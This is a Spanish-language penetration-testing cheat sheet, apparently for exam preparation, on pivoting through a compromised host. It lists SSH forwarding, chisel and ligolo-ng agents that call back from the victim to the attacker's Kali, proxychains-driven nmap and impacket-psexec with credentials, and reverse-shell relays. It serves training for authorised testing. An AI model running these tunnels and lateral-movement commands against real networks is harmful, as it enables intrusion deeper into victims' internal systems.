# Comandos — Pivoting y Port Forwarding

> Desde un host comprometido (pivot), alcanzar una **segunda red** o un servicio que solo escucha en localhost.
> ⚠️ **Examen: no se puede pivotar con Metasploit.** Usa SSH, chisel, ligolo-ng o socat.
> Variables: `$LHOST` (tu Kali), `$IP` (pivot).

## 🧭 Ruta rápida

1. **Detecta** que hay más red: `ip a`, `ip route`, `arp -a`, `ss -tlnp` (servicios en 127.0.0.1). (sección 1)
2. ¿Necesitas **un puerto** interno concreto? → **port forward** (SSH `-L` o chisel). (secciones 2-3)
3. ¿Quieres **escanear/atacar toda una red** interna? → **SOCKS** (SSH `-D` o chisel `R:socks`) + **proxychains**, o **ligolo-ng** (ruta por interfaz). (secciones 3-5)
4. ¿El host interno debe **devolverte un reverse shell**? → **remote forward** o relay en el pivot. (sección 6)
- **Elige herramienta:** hay SSH → `ssh -L/-D`. No hay SSH → `chisel`. Red entera cómoda → `ligolo-ng`.

---

## 1. Detectar más red

```bash
# Linux (en el pivot)
ip a; ip route; arp -a
ss -tlnp                                   # servicios solo en 127.0.0.1
for i in $(seq 1 254); do ping -c1 -W1 10.10.20.$i | grep "bytes from"; done
# Windows
ipconfig /all & route print & arp -a
```

## 2. SSH port forwarding

```bash
# Local forward: expón un puerto interno en TU Kali
ssh -L 8000:127.0.0.1:3306 user@$IP        # 127.0.0.1:8000(Kali) → 3306 del pivot
ssh -L 8000:10.10.20.5:80 user@$IP          # → puerto 80 de un host interno
# Remote forward: el pivot reenvía hacia tu Kali (p. ej. para recibir un reverse shell)
ssh -R 4444:127.0.0.1:4444 user@$IP
# Dynamic (SOCKS) → con proxychains
ssh -D 1080 user@$IP
# sin shell interactiva:
ssh -fN -L 8000:127.0.0.1:3306 user@$IP
```

**Opciones:**

| Opción | Origen | Qué hace |
|--------|--------|----------|
| `ssh -L local:host:puerto` | *local* | abre un puerto en TU Kali que sale hacia el destino |
| `ssh -R` | *remote* | abre un puerto en el pivot que vuelve a tu Kali |
| `ssh -D` | *dynamic* | proxy SOCKS dinámico (toda una red) |
| `ssh -f` / `-N` | — | segundo plano / sin abrir shell |

## 3. Chisel (sin SSH; túnel sobre HTTP)

```bash
# Kali (servidor)
./chisel server -p 8000 --reverse
# Víctima/pivot (cliente) → SOCKS inverso
./chisel client $LHOST:8000 R:socks
# Port forward puntual (expón 10.10.20.5:80 en Kali:9000)
./chisel client $LHOST:8000 R:9000:10.10.20.5:80
```

## 4. Ligolo-ng (red entera por interfaz, muy cómodo)

```bash
# Kali
sudo ip tuntap add user $USER mode tun ligolo && sudo ip link set ligolo up
./proxy -selfcert
# Víctima (agent)
./agent -connect $LHOST:11601 -ignore-cert
# En la consola de ligolo:
#   session   → elige la sesión
#   start_tunnel (o 'start')
sudo ip route add 10.10.20.0/24 dev ligolo
# Ahora accedes a 10.10.20.0/24 directo desde Kali (nmap -sS incluido)
```

## 5. proxychains (herramientas de Kali a través del túnel)

```bash
# /etc/proxychains4.conf → al final:
#   socks5 127.0.0.1 1080        (coincide con ssh -D o chisel R:socks)
proxychains -q nmap -sT -Pn -p 80,445,3389 10.10.20.5
proxychains -q nxc smb 10.10.20.5 -u user -p pass
proxychains -q xfreerdp /u:user /p:pass /v:10.10.20.5 /cert:ignore
proxychains -q impacket-psexec dom/user:pass@10.10.20.5
```
> Por SOCKS usa escaneos **TCP connect** (`-sT`) y `-Pn`; el SYN scan no pasa.

## 6. Reverse shell desde la red interna

Si el host interno no te alcanza directo, haz que el reverse shell llegue a tu listener a través del pivot:

```bash
# ligolo: añade un listener en el agent que reenvíe 4444 → Kali:4444
# chisel: ./chisel client $LHOST:8000 R:4444:127.0.0.1:4444
# ssh:    ssh -R 4444:127.0.0.1:4444 user@$IP
# y en el host interno apunta el reverse shell a la IP del pivot:4444
```

## 7. socat (relay simple)

```bash
# En el pivot: reenvía su :1234 al host interno :80
socat TCP-LISTEN:1234,fork TCP:10.10.20.5:80 &
```

## Qué llevarte

- [ ] Segunda red/hosts internos identificados.
- [ ] Túnel estable (SOCKS o ruta) funcionando.
- [ ] Servicios internos (incl. solo-localhost) alcanzables desde Kali.
- [ ] Documenta el método de pivot para el informe.
